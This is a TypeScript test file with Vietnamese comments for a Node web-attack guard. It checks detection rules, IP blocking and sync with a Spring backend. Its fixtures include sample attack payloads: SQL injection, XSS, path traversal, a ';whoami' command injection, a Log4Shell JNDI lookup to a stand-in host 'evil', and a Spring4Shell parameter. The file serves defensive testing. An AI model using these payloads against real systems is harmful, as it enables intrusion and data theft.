// Agent chống tấn công web (tầng giao diện, Node): cùng bộ luật với Java — các mẫu ở đây khớp với WebGuardTest.java.
import { describe, expect, it } from 'vitest';
import { createWebGuard, matchAttack, type GuardEvent } from './web-guard.js';

const hit = (url: string, headers: Record<string, string> = {}, method = 'GET') => matchAttack({ method, url, headers })?.id ?? null;

describe('bộ luật (Node đọc cùng web-guard-rules.json với Java)', () => {
  it('nhận ra các kiểu tấn công phổ biến', () => {
    expect(hit('/api/records?patientIdx=1%27%20UNION%20SELECT%20password%20FROM%20users--')).toBe('SQLI');
    expect(hit('/api/records?id=1+or+1=1')).toBe('SQLI');
    expect(hit('/api/records?u=%27%20or%20%27a%27%3D%27a')).toBe('SQLI');
    expect(hit('/api/records?id=1%3B%20SELECT%20SLEEP(5)')).toBe('SQLI');
    expect(hit('/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E')).toBe('XSS');
    expect(hit('/?q=<img src=x onerror=alert(1)>')).toBe('XSS');
    expect(hit('/api/app/..%2F..%2F..%2Fetc%2Fpasswd')).toBe('DUYET_THU_MUC');
    expect(hit('/api/records?f=%252e%252e%252fwindows%252fwin.ini')).toBe('DUYET_THU_MUC');
    expect(hit('/api/records?ip=1.1.1.1%3Bwhoami')).toBe('CHEN_LENH');
    expect(hit('/api/config', { 'x-api-version': '${jndi:ldap://evil/a}' })).toBe('LOG4SHELL');
    expect(hit('/api/config?class.module.classLoader.resources.context=1')).toBe('SPRING4SHELL');
    expect(hit('/.env')).toBe('DO_TIM');
    expect(hit('/wp-login.php')).toBe('DO_TIM');
    expect(hit('/', { 'user-agent': 'sqlmap/1.8#stable' })).toBe('CONG_CU_QUET');
    expect(hit('/', {}, 'TRACE')).toBe('PHUONG_THUC_CAM');
  });
  it('không báo nhầm lưu lượng của chính ứng dụng; chuỗi mã hoá hỏng không làm lỗi', () => {
    for (const u of ['/', '/index.html', '/assets/index-Bc3_d9aF.js', '/favicon.ico', '/manifest.webmanifest', '/?patientCode=999000000001', '/api/search?q=Nguy%E1%BB%85n%20Th%E1%BB%8B%20%C3%81nh',
      '/api/search?q=O%27Brien', '/api/search?q=union%20station', '/%', '/%c0', '/a%zz', '//['])
      expect(hit(u), u).toBeNull();
    for (const ua of ['Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/131.0 Mobile Safari/537.36', 'node', 'Electron/44.0']) expect(hit('/', { 'user-agent': ua, referer: 'https://localhost:5443/' }), ua).toBeNull();
    expect(hit('/', { authorization: 'Bearer ${jndi:x}', 'x-service-token': '${jndi:x}' }), 'không đọc header bí mật').toBeNull();
  });
});

const make = (extra: Parameters<typeof createWebGuard>[0] = {}) => {
  let t = 1_000_000;
  const sent: GuardEvent[] = [];
  const guard = createWebGuard({ now: () => t, report: async (e) => { sent.push(e); return true; }, notFound: { threshold: 5, windowMs: 60_000 }, flood: { threshold: 20, windowMs: 10_000 }, ...extra });
  return { guard, sent, tick: (ms: number) => { t += ms; } };
};
const bad = { method: 'GET', url: '/.env', headers: {} };
const ok = { method: 'GET', url: '/index.html', headers: {} };
const settle = () => new Promise((r) => setTimeout(r, 0));

describe('phản ứng: chặn, khoá, báo cáo', () => {
  it('mức cao: chặn + khoá ngay, tăng dần khi tái phạm; báo khoá TRƯỚC rồi báo phát hiện', () => {
    const { guard, sent, tick } = make();
    expect(guard.check('::ffff:192.168.1.66', bad)).toEqual({ code: 'REQUEST_BLOCKED', retryAfterSeconds: 900 });
    expect(sent.map((e) => [e.type, e.subject])).toEqual([['WEB_IP_BLOCKED', '192.168.1.66'], ['WEB_ATTACK', '192.168.1.66']]);
    expect(guard.check('192.168.1.66', ok)).toMatchObject({ code: 'IP_BLOCKED' });
    expect(guard.check('192.168.1.67', ok)).toBeNull();
    tick(901_000);
    expect(guard.check('192.168.1.66', ok)).toBeNull();
    expect(guard.check('192.168.1.66', bad)?.retryAfterSeconds).toBe(3600);
    tick(3_601_000);
    expect(guard.check('192.168.1.66', bad)?.retryAfterSeconds).toBe(24 * 3600);
  });
  it('mức vừa: chặn từng yêu cầu, khoá ở lần thứ ba', () => {
    const { guard } = make();
    const xss = { method: 'GET', url: '/?q=%3Cscript%3E', headers: {} };
    guard.check('10.1.1.1', xss); guard.check('10.1.1.1', xss);
    expect(guard.blockedSeconds('10.1.1.1')).toBe(0);
    guard.check('10.1.1.1', xss);
    expect(guard.blockedSeconds('10.1.1.1')).toBeGreaterThan(0);
  });
  it('không khoá chính máy chủ và danh sách cho phép (vẫn từ chối yêu cầu độc hại)', () => {
    const { guard } = make({ allow: ['10.0.0.99'] });
    for (const ip of ['127.0.0.1', '::1', '::ffff:127.0.0.1', '10.0.0.99']) {
      expect(guard.check(ip, bad)?.code).toBe('REQUEST_BLOCKED');
      expect(guard.check(ip, ok)).toBeNull();
    }
  });
  it('quét đường dẫn (nhiều 404) và gửi dồn dập bị khoá', () => {
    const { guard } = make();
    for (let i = 0; i < 4; i++) guard.observeNotFound('10.2.2.2');
    expect(guard.blockedSeconds('10.2.2.2')).toBe(0);
    guard.observeNotFound('10.2.2.2');
    expect(guard.blockedSeconds('10.2.2.2')).toBeGreaterThan(0);
    let refused = false;
    for (let i = 0; i < 30; i++) refused ||= !!guard.check('10.3.3.3', ok);
    expect(refused).toBe(true);
  });
  it('chế độ monitor chỉ ghi, off thì không làm gì', () => {
    const watch = make({ mode: 'monitor' });
    expect(watch.guard.check('10.4.4.4', bad)).toBeNull();
    expect(watch.guard.blockedSeconds('10.4.4.4')).toBe(0);
    expect(watch.sent.map((e) => e.type)).toEqual(['WEB_ATTACK']);
    const off = make({ mode: 'off' });
    expect(off.guard.check('10.4.4.4', bad)).toBeNull();
    expect(off.sent).toHaveLength(0);
  });
  it('quản trị mở khoá trên Spring thì tầng này mở theo; Spring không trả lời hoặc chưa nhận báo cáo thì giữ nguyên', async () => {
    const a = make();
    a.guard.check('10.5.5.5', bad);
    await settle();
    a.tick(6000);
    const state = (ips: string[], paused = false) => async () => ({ paused, bans: ips.map((ip) => ({ ip, until: new Date(1e13).toISOString() })) });
    await expect(a.guard.sync(async () => { throw new Error('Spring tắt'); })).rejects.toThrow();
    await a.guard.sync(state(['10.5.5.5']));
    expect(a.guard.blockedSeconds('10.5.5.5')).toBeGreaterThan(0);
    await a.guard.sync(state([]));
    expect(a.guard.blockedSeconds('10.5.5.5')).toBe(0);

    const b = make({ report: async () => false });
    b.guard.check('10.6.6.6', bad);
    await settle();
    b.tick(6000);
    await b.guard.sync(state([]));
    expect(b.guard.blockedSeconds('10.6.6.6')).toBeGreaterThan(0);

    // Địa chỉ Spring đang khoá cũng bị khoá ở tầng này; dừng khẩn cấp thì gỡ hết và chỉ ghi nhận.
    const c = make();
    await c.guard.sync(state(['10.7.7.7']));
    expect(c.guard.check('10.7.7.7', ok)?.code).toBe('IP_BLOCKED');
    await c.guard.sync(state(['10.7.7.7'], true));
    expect(c.guard.check('10.7.7.7', ok)).toBeNull();
    expect(c.guard.check('10.8.8.8', bad)).toBeNull();
    expect(c.guard.blockedSeconds('10.8.8.8')).toBe(0);
    await c.guard.sync(state([]));
    expect(c.guard.check('10.8.8.8', bad)?.code).toBe('REQUEST_BLOCKED');
  });
});
